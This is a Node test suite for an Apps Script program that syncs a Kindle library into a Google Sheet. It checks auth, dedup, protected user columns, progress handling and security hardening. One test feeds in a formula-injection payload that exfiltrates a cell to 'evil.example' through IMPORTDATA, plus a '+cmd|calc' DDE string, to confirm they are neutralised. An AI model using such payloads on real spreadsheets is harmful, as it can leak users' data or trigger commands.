import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import vm from 'node:vm';
import crypto from 'node:crypto';
import { fileURLToPath } from 'node:url';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const CODE_GS_PATH = path.resolve(__dirname, '..', 'apps-script', 'Code.gs');
const CODE_GS_SOURCE = fs.readFileSync(CODE_GS_PATH, 'utf8');

/**
 * High-fidelity mock Google Apps Script runtime for executing apps-script/Code.gs directly.
 */
function createMockGasEnv() {
  const scriptProperties = new Map();
  const scriptCache = new Map();
  const sheets = new Map();
  const writeAuditLog = [];
  let lockCount = 0;
  let lockAcquireTotal = 0;
  let lockReleaseTotal = 0;

  class MockRange {
    constructor(sheet, row, col, numRows, numCols) {
      this.sheet = sheet;
      this.row = row;
      this.col = col;
      this.numRows = numRows;
      this.numCols = numCols;
    }

    getValues() {
      const out = [];
      for (let r = 0; r < this.numRows; r++) {
        const rowArr = [];
        for (let c = 0; c < this.numCols; c++) {
          rowArr.push(this.sheet._getCell(this.row + r, this.col + c));
        }
        out.push(rowArr);
      }
      return out;
    }

    setValues(matrix) {
      assert.equal(matrix.length, this.numRows, 'Row count mismatch in setValues');
      writeAuditLog.push({
        sheet: this.sheet.name,
        startRow: this.row,
        startCol: this.col,
        endCol: this.col + this.numCols - 1,
        numRows: this.numRows
      });
      for (let r = 0; r < this.numRows; r++) {
        assert.equal(matrix[r].length, this.numCols, 'Column count mismatch in setValues');
        for (let c = 0; c < this.numCols; c++) {
          this.sheet._setCell(this.row + r, this.col + c, matrix[r][c]);
        }
      }
      return this;
    }

    setFontWeight() { return this; }
    setFontColor() { return this; }
    setBackground() { return this; }
    setVerticalAlignment() { return this; }
    setWrap() { return this; }
    setNote() { return this; }
    setNumberFormat(fmt) {
      this.sheet.formats.push({
        row: this.row,
        col: this.col,
        numRows: this.numRows,
        numCols: this.numCols,
        format: fmt
      });
      return this;
    }
    applyRowBanding() {
      this.sheet.bandings.push({ applied: true });
      return { setHeaderRowColor() {} };
    }
  }

  class MockSheet {
    constructor(name) {
      this.name = name;
      this.grid = []; // 0-indexed rows of 0-indexed cols
      this.maxCols = 14;
      this.frozenRows = 0;
      this.formats = [];
      this.bandings = [];
    }

    getName() { return this.name; }
    getMaxColumns() { return this.maxCols; }
    getMaxRows() { return Math.max(this.grid.length, 100); }
    insertColumnsAfter(_after, count) { this.maxCols += count; }
    setFrozenRows(n) { this.frozenRows = n; }
    setRowHeight() {}
    setColumnWidth() {}
    getBandings() { return this.bandings; }

    getLastRow() {
      for (let r = this.grid.length - 1; r >= 0; r--) {
        const row = this.grid[r] || [];
        if (row.some((v) => v !== '' && v !== null && v !== undefined)) {
          return r + 1;
        }
      }
      return 0;
    }

    getRange(row, col, numRows = 1, numCols = 1) {
      return new MockRange(this, row, col, numRows, numCols);
    }

    _getCell(row1, col1) {
      const row = this.grid[row1 - 1];
      if (!row || col1 - 1 >= row.length) return '';
      const val = row[col1 - 1];
      return val === undefined ? '' : val;
    }

    _setCell(row1, col1, val) {
      while (this.grid.length < row1) {
        this.grid.push([]);
      }
      const row = this.grid[row1 - 1];
      while (row.length < col1) {
        row.push('');
      }
      row[col1 - 1] = val;
    }
  }

  const mockSpreadsheet = {
    getSheetByName(name) { return sheets.get(name) || null; },
    insertSheet(name) {
      const s = new MockSheet(name);
      sheets.set(name, s);
      return s;
    },
    setActiveSheet() {},
    getUrl() { return 'https://docs.google.com/spreadsheets/d/mock-sheet-id/edit'; }
  };

  const sandbox = {
    SpreadsheetApp: {
      BandingTheme: { LIGHT_GREY: 'LIGHT_GREY' },
      getActiveSpreadsheet: () => mockSpreadsheet,
      getUi: () => ({
        ButtonSet: { OK: 'OK', YES_NO: 'YES_NO' },
        Button: { YES: 'YES', NO: 'NO' },
        alert: () => 'YES',
        showModalDialog: () => {},
        createMenu: () => {
          const menu = {
            addItem: () => menu,
            addSeparator: () => menu,
            addToUi: () => {}
          };
          return menu;
        }
      })
    },
    PropertiesService: {
      getScriptProperties: () => ({
        getProperty: (k) => (scriptProperties.has(k) ? scriptProperties.get(k) : null),
        setProperty: (k, v) => scriptProperties.set(k, String(v))
      })
    },
    CacheService: {
      getScriptCache: () => ({
        get: (k) => (scriptCache.has(k) ? scriptCache.get(k) : null),
        put: (k, v) => scriptCache.set(k, String(v)),
        remove: (k) => scriptCache.delete(k)
      })
    },
    LockService: {
      getScriptLock: () => ({
        waitLock: () => {
          lockCount++;
          lockAcquireTotal++;
        },
        releaseLock: () => {
          lockCount--;
          lockReleaseTotal++;
        }
      })
    },
    Utilities: {
      DigestAlgorithm: { SHA_256: 'SHA_256' },
      getUuid: () => crypto.randomUUID(),
      computeDigest: (_alg, str) => Array.from(crypto.createHash('sha256').update(String(str)).digest())
    },
    HtmlService: {
      createHtmlOutput: (html) => ({
        html,
        setWidth() { return this; },
        setHeight() { return this; }
      })
    },
    ContentService: {
      MimeType: { JSON: 'application/json' },
      createTextOutput: (content) => ({
        content,
        mimeType: null,
        setMimeType(mt) {
          this.mimeType = mt;
          return this;
        },
        getContent() { return this.content; }
      })
    },
    Date,
    Math,
    JSON,
    Number,
    String,
    Boolean,
    Array,
    Object,
    isNaN,
    isFinite
  };

  vm.createContext(sandbox);
  vm.runInContext(CODE_GS_SOURCE, sandbox, { filename: 'Code.gs' });

  return {
    gas: sandbox,
    sheets,
    scriptProperties,
    writeAuditLog,
    getLockStats: () => ({ activeLocks: lockCount, acquired: lockAcquireTotal, released: lockReleaseTotal })
  };
}

function parseGasOutput(textOutput) {
  assert.equal(textOutput.mimeType, 'application/json');
  return JSON.parse(textOutput.getContent());
}

test('setupKindleSyncSheet creates Library tab, headers A:N, percentage formatting, and secret token', () => {
  const env = createMockGasEnv();
  env.gas.setupKindleSyncSheet();

  const sheet = env.sheets.get('Library');
  assert.ok(sheet, 'Library sheet should be created');
  assert.equal(sheet.frozenRows, 1);

  const headers = sheet.getRange(1, 1, 1, 14).getValues()[0];
  assert.deepEqual(headers, [
    'ASIN',
    'Title',
    'Authors',
    'Origin',
    'Loan Status',
    'Reading Status',
    'Percent Read',
    'Acquired Date',
    'Kindle Sync Date',
    'Last Sheet Sync',
    'Rating',
    'Notes',
    'Tags',
    'Manual Status Override'
  ]);

  const pctFormat = sheet.formats.find((f) => f.col === 7 && f.format === '0%');
  assert.ok(pctFormat, 'Column G (Percent Read) must be formatted as 0%');

  const token = env.scriptProperties.get('KINDLE_SYNC_SECRET_TOKEN');
  assert.match(token, /^k2s_[a-f0-9]{64}$/);
});

test('doGet enforces token validation and serves ping & syncMap endpoints', () => {
  const env = createMockGasEnv();
  env.gas.setupKindleSyncSheet();
  const token = env.scriptProperties.get('KINDLE_SYNC_SECRET_TOKEN');

  const unauthorized = parseGasOutput(env.gas.doGet({ parameter: { action: 'ping', token: 'wrong' } }));
  assert.equal(unauthorized.ok, false);
  assert.match(unauthorized.error, /Unauthorized/i);

  const pingRes = parseGasOutput(env.gas.doGet({ parameter: { action: 'ping', token } }));
  assert.equal(pingRes.ok, true);
  assert.equal(pingRes.sheetName, 'Library');
  assert.equal(pingRes.bookCount, 0);

  // Add a book via doPost then verify syncMap
  const postRes = parseGasOutput(
    env.gas.doPost({
      postData: {
        contents: JSON.stringify({
          token,
          books: [
            {
              asin: 'B08FHBV4ZX',
              title: 'Project Hail Mary',
              authors: 'Andy Weir',
              origin: 'Purchase',
              loanStatus: 'Owned',
              percentageRead: 65,
              acquiredDate: '2024-03-14',
              kindleSyncDate: '2024-10-04T06:28:56.000Z'
            }
          ]
        })
      }
    })
  );
  assert.equal(postRes.ok, true);
  assert.equal(postRes.added, 1);

  const syncMapRes = parseGasOutput(env.gas.doGet({ parameter: { action: 'syncMap', token } }));
  assert.equal(syncMapRes.ok, true);
  assert.equal(syncMapRes.syncMap['B08FHBV4ZX'], '2024-10-04T06:28:56.000Z');
  assert.equal(syncMapRes.percentMap['B08FHBV4ZX'], 0.65);
});

test('doPost deduplicates duplicate ASINs within a single batch and computes accurate counts', () => {
  const env = createMockGasEnv();
  env.gas.setupKindleSyncSheet();
  const token = env.scriptProperties.get('KINDLE_SYNC_SECRET_TOKEN');

  const firstRes = parseGasOutput(
    env.gas.doPost({
      postData: {
        contents: JSON.stringify({
          token,
          books: [
            {
              asin: 'B08FHBV4ZX',
              title: 'Project Hail Mary',
              authors: 'Andy Weir',
              origin: 'Purchase',
              loanStatus: 'Owned',
              percentageRead: 20,
              kindleSyncDate: '2024-09-01T00:00:00.000Z'
            },
            {
              asin: 'B08FHBV4ZX',
              title: 'Project Hail Mary',
              authors: 'Andy Weir',
              origin: 'Purchase',
              loanStatus: 'Owned',
              percentageRead: 65,
              acquiredDate: '2024-03-14',
              kindleSyncDate: '2024-10-04T06:28:56.000Z'
            }
          ]
        })
      }
    })
  );

  assert.equal(firstRes.ok, true);
  assert.equal(firstRes.added, 1);
  assert.equal(firstRes.updated, 0);

  const sheet = env.sheets.get('Library');
  assert.equal(sheet.getLastRow(), 2);
  const row = sheet.getRange(2, 1, 1, 10).getValues()[0];
  assert.equal(row[0], 'B08FHBV4ZX');
  assert.equal(row[5], 'Reading');
  assert.equal(row[6], 0.65);
  assert.equal(row[7], '2024-03-14');
  assert.equal(row[8], '2024-10-04T06:28:56.000Z');

  // Re-posting identical data marks it unchanged instead of updated
  const secondRes = parseGasOutput(
    env.gas.doPost({
      postData: {
        contents: JSON.stringify({
          token,
          books: [
            {
              asin: 'B08FHBV4ZX',
              title: 'Project Hail Mary',
              authors: 'Andy Weir',
              origin: 'Purchase',
              loanStatus: 'Owned',
              percentageRead: 65,
              acquiredDate: '2024-03-14',
              kindleSyncDate: '2024-10-04T06:28:56.000Z'
            }
          ]
        })
      }
    })
  );
  assert.equal(secondRes.added, 0);
  assert.equal(secondRes.updated, 0);
  assert.equal(secondRes.unchanged, 1);

  // Verify ScriptLock was acquired and properly released
  const lockStats = env.getLockStats();
  assert.equal(lockStats.activeLocks, 0);
  assert.equal(lockStats.acquired, 2);
  assert.equal(lockStats.released, 2);
});

test('Preserves manual rows (blank ASIN and MANUAL-*) and NEVER overwrites user columns K:N', () => {
  const env = createMockGasEnv();
  env.gas.setupKindleSyncSheet();
  const token = env.scriptProperties.get('KINDLE_SYNC_SECRET_TOKEN');
  const sheet = env.sheets.get('Library');

  // Seed 3 rows: 1 synced Kindle book with user notes in K:N, 1 blank-ASIN paperback, 1 MANUAL-* audiobook
  sheet.getRange(2, 1, 3, 14).setValues([
    [
      'B08FHBV4ZX', 'Project Hail Mary', 'Andy Weir', 'Purchase', 'Owned', 'Reading', 0.4,
      '2024-03-14', '2024-09-01T00:00:00.000Z', '2024-09-01T00:00:00.000Z',
      5, 'Loved Rocky!', 'sci-fi, favorite', 'Keep forever'
    ],
    [
      '', 'Dune (Paperback)', 'Frank Herbert', 'Manual', 'Manual', 'Finished', 1,
      '2020-01-01', '', '',
      5, 'Hardcover edition on shelf', 'classic', 'Finished'
    ],
    [
      'MANUAL-001', 'Atomic Habits (Audiobook)', 'James Clear', 'Manual', 'Manual', 'Reading', 0.5,
      '2023-05-01', '', '',
      4, 'Listening on commute', 'nonfiction', ''
    ]
  ]);

  // Clear audit log from test setup before running sync
  env.writeAuditLog.length = 0;

  const res = parseGasOutput(
    env.gas.doPost({
      postData: {
        contents: JSON.stringify({
          token,
          books: [
            {
              asin: 'B08FHBV4ZX',
              title: 'Project Hail Mary',
              authors: 'Andy Weir',
              origin: 'Purchase',
              loanStatus: 'Owned',
              percentageRead: 98,
              kindleSyncDate: '2024-10-05T12:00:00.000Z'
            }
          ]
        })
      }
    })
  );

  assert.equal(res.ok, true);
  assert.equal(res.updated, 1);
  assert.equal(res.manualRowsPreserved, 2);

  // Strictly verify NO sync write ever touched columns beyond J (col 10)
  for (const write of env.writeAuditLog) {
    assert.ok(
      write.endCol <= 10,
      `Sync wrote into column ${write.endCol}, violating user-owned column boundary K:N!`
    );
  }

  // Verify row 2 updated A:J and preserved K:N intact
  const updatedRow = sheet.getRange(2, 1, 1, 14).getValues()[0];
  assert.equal(updatedRow[5], 'Finished');
  assert.equal(updatedRow[6], 0.98);
  assert.deepEqual(updatedRow.slice(10, 14), [5, 'Loved Rocky!', 'sci-fi, favorite', 'Keep forever']);

  // Verify manual rows 3 & 4 remained untouched (never deleted or overwritten)
  assert.equal(sheet.getRange(3, 2).getValues()[0][0], 'Dune (Paperback)');
  assert.equal(sheet.getRange(3, 12).getValues()[0][0], 'Hardcover edition on shelf');
  assert.equal(sheet.getRange(4, 1).getValues()[0][0], 'MANUAL-001');
  assert.equal(sheet.getRange(4, 12).getValues()[0][0], 'Listening on commute');
});

test('Monotonic Progress Guard protects 65% progress from 0% or null borrow-log overwrites', () => {
  const env = createMockGasEnv();
  env.gas.setupKindleSyncSheet();
  const token = env.scriptProperties.get('KINDLE_SYNC_SECRET_TOKEN');
  const sheet = env.sheets.get('Library');

  // Initial sync: Active library loan at 65%
  parseGasOutput(
    env.gas.doPost({
      postData: {
        contents: JSON.stringify({
          token,
          books: [
            {
              asin: 'B09LIBBY01',
              title: 'Tomorrow, and Tomorrow, and Tomorrow',
              authors: 'Gabrielle Zevin',
              origin: 'Library Loan',
              loanStatus: 'Active Loan',
              percentageRead: 65,
              kindleSyncDate: '2024-10-04T06:28:56.000Z'
            }
          ]
        })
      }
    })
  );

  // Subsequent sync: Loan returned — arrives from MYCD with percentageRead: null
  const returnedRes = parseGasOutput(
    env.gas.doPost({
      postData: {
        contents: JSON.stringify({
          token,
          books: [
            {
              asin: 'B09LIBBY01',
              title: 'Tomorrow, and Tomorrow, and Tomorrow',
              authors: 'Gabrielle Zevin',
              origin: 'Library Loan',
              loanStatus: 'Returned Loan',
              percentageRead: null,
              source: 'mycd'
            }
          ]
        })
      }
    })
  );
  assert.equal(returnedRes.updated, 1);

  let row = sheet.getRange(2, 1, 1, 10).getValues()[0];
  assert.equal(row[4], 'Returned Loan');
  assert.equal(row[5], 'Reading', 'Reading Status must remain Reading');
  assert.equal(row[6], 0.65, 'Percent Read 65% must be preserved when MYCD sends null');

  // Subsequent sync: Stage 1 reports 0% without forceResetProgress -> still protected!
  parseGasOutput(
    env.gas.doPost({
      postData: {
        contents: JSON.stringify({
          token,
          books: [
            {
              asin: 'B09LIBBY01',
              title: 'Tomorrow, and Tomorrow, and Tomorrow',
              authors: 'Gabrielle Zevin',
              origin: 'Library Loan',
              loanStatus: 'Returned Loan',
              percentageRead: 0
            }
          ]
        })
      }
    })
  );
  row = sheet.getRange(2, 1, 1, 10).getValues()[0];
  assert.equal(row[5], 'Reading');
  assert.equal(row[6], 0.65, 'Percent Read 65% must NOT be clobbered by 0%');

  // With forceResetProgress: true -> explicit reset is allowed
  parseGasOutput(
    env.gas.doPost({
      postData: {
        contents: JSON.stringify({
          token,
          forceResetProgress: true,
          books: [
            {
              asin: 'B09LIBBY01',
              title: 'Tomorrow, and Tomorrow, and Tomorrow',
              authors: 'Gabrielle Zevin',
              origin: 'Library Loan',
              loanStatus: 'Returned Loan',
              percentageRead: 0
            }
          ]
        })
      }
    })
  );
  row = sheet.getRange(2, 1, 1, 10).getValues()[0];
  assert.equal(row[5], 'Unread');
  assert.equal(row[6], 0);
});

test('Append/Update only: never deletes rows absent from incoming sync payload', () => {
  const env = createMockGasEnv();
  env.gas.setupKindleSyncSheet();
  const token = env.scriptProperties.get('KINDLE_SYNC_SECRET_TOKEN');
  const sheet = env.sheets.get('Library');

  parseGasOutput(
    env.gas.doPost({
      postData: {
        contents: JSON.stringify({
          token,
          books: [
            { asin: 'B001', title: 'Book One', authors: 'Author A', origin: 'Library Loan', loanStatus: 'Active Loan', percentageRead: 50 },
            { asin: 'B002', title: 'Book Two', authors: 'Author B', origin: 'Purchase', loanStatus: 'Owned', percentageRead: 100 }
          ]
        })
      }
    })
  );

  // Next sync only includes B002 (B001 disappeared from Cloud Reader)
  parseGasOutput(
    env.gas.doPost({
      postData: {
        contents: JSON.stringify({
          token,
          books: [
            { asin: 'B002', title: 'Book Two', authors: 'Author B', origin: 'Purchase', loanStatus: 'Owned', percentageRead: 100 }
          ]
        })
      }
    })
  );

  assert.equal(sheet.getLastRow(), 3, 'Absent book B001 must remain permanently in sheet');
  assert.equal(sheet.getRange(2, 1).getValues()[0][0], 'B001');
  assert.equal(sheet.getRange(3, 1).getValues()[0][0], 'B002');
});

test('Security hardening: POST ping/syncMap, formula injection neutralization, batch cap, rate limiting, and Date object equality', () => {
  const env = createMockGasEnv();
  env.gas.setupKindleSyncSheet();
  const token = env.scriptProperties.get('KINDLE_SYNC_SECRET_TOKEN');
  const sheet = env.sheets.get('Library');

  // 1. POST ping & syncMap (keeps token strictly out of URL query strings)
  const postPing = parseGasOutput(
    env.gas.doPost({ postData: { contents: JSON.stringify({ token, action: 'ping' }) } })
  );
  assert.equal(postPing.ok, true);
  assert.equal(postPing.sheetName, 'Library');

  // 2. Formula injection neutralization (CWE-1236)
  parseGasOutput(
    env.gas.doPost({
      postData: {
        contents: JSON.stringify({
          token,
          books: [
            {
              asin: 'B_INJECT',
              title: '=IMPORTDATA("https://evil.example/?x="&L2)',
              authors: '+cmd|calc',
              origin: 'Purchase',
              loanStatus: 'Owned',
              percentageRead: 10,
              acquiredDate: '2013-07-15',
              kindleSyncDate: '2026-11-26T18:37:00.000Z'
            }
          ]
        })
      }
    })
  );

  const writtenRow = sheet.getRange(2, 1, 1, 10).getValues()[0];
  assert.equal(writtenRow[1], '\'=IMPORTDATA("https://evil.example/?x="&L2)');
  assert.equal(writtenRow[2], '\'+cmd|calc');

  // 3. Google Sheets converts YYYY-MM-DD strings into Date objects: re-sync must count as unchanged!
  sheet.getRange(2, 8, 1, 1).setValues([[new Date(2013, 6, 15)]]);
  const resyncRes = parseGasOutput(
    env.gas.doPost({
      postData: {
        contents: JSON.stringify({
          token,
          books: [
            {
              asin: 'B_INJECT',
              title: '=IMPORTDATA("https://evil.example/?x="&L2)',
              authors: '+cmd|calc',
              origin: 'Purchase',
              loanStatus: 'Owned',
              percentageRead: 10,
              acquiredDate: '2013-07-15',
              kindleSyncDate: '2026-11-26T18:37:00.000Z'
            }
          ]
        })
      }
    })
  );
  assert.equal(resyncRes.updated, 0);
  assert.equal(resyncRes.unchanged, 1);

  // 4. POST syncMap works cleanly
  const postSyncMap = parseGasOutput(
    env.gas.doPost({ postData: { contents: JSON.stringify({ token, action: 'syncMap' }) } })
  );
  assert.equal(postSyncMap.ok, true);
  assert.equal(postSyncMap.syncMap['B_INJECT'], '2026-11-26T18:37:00.000Z');

  // 5. Batch size limit rejects oversized arrays (> 500 books)
  const hugeBatch = Array.from({ length: 501 }, (_, i) => ({ asin: `B${i}`, title: 'T' }));
  const hugeRes = parseGasOutput(
    env.gas.doPost({ postData: { contents: JSON.stringify({ token, books: hugeBatch }) } })
  );
  assert.equal(hugeRes.ok, false);
  assert.match(hugeRes.error, /maximum limit/i);

  // 6. Rate limiting locks out after 20 failed auth attempts
  for (let i = 0; i < 20; i++) {
    const bad = parseGasOutput(
      env.gas.doPost({ postData: { contents: JSON.stringify({ token: 'wrong', action: 'ping' }) } })
    );
    assert.equal(bad.ok, false);
  }
  const lockedOut = parseGasOutput(
    env.gas.doPost({ postData: { contents: JSON.stringify({ token, action: 'ping' }) } })
  );
  assert.equal(lockedOut.ok, false);
  assert.match(lockedOut.error, /Too many failed/i);
});
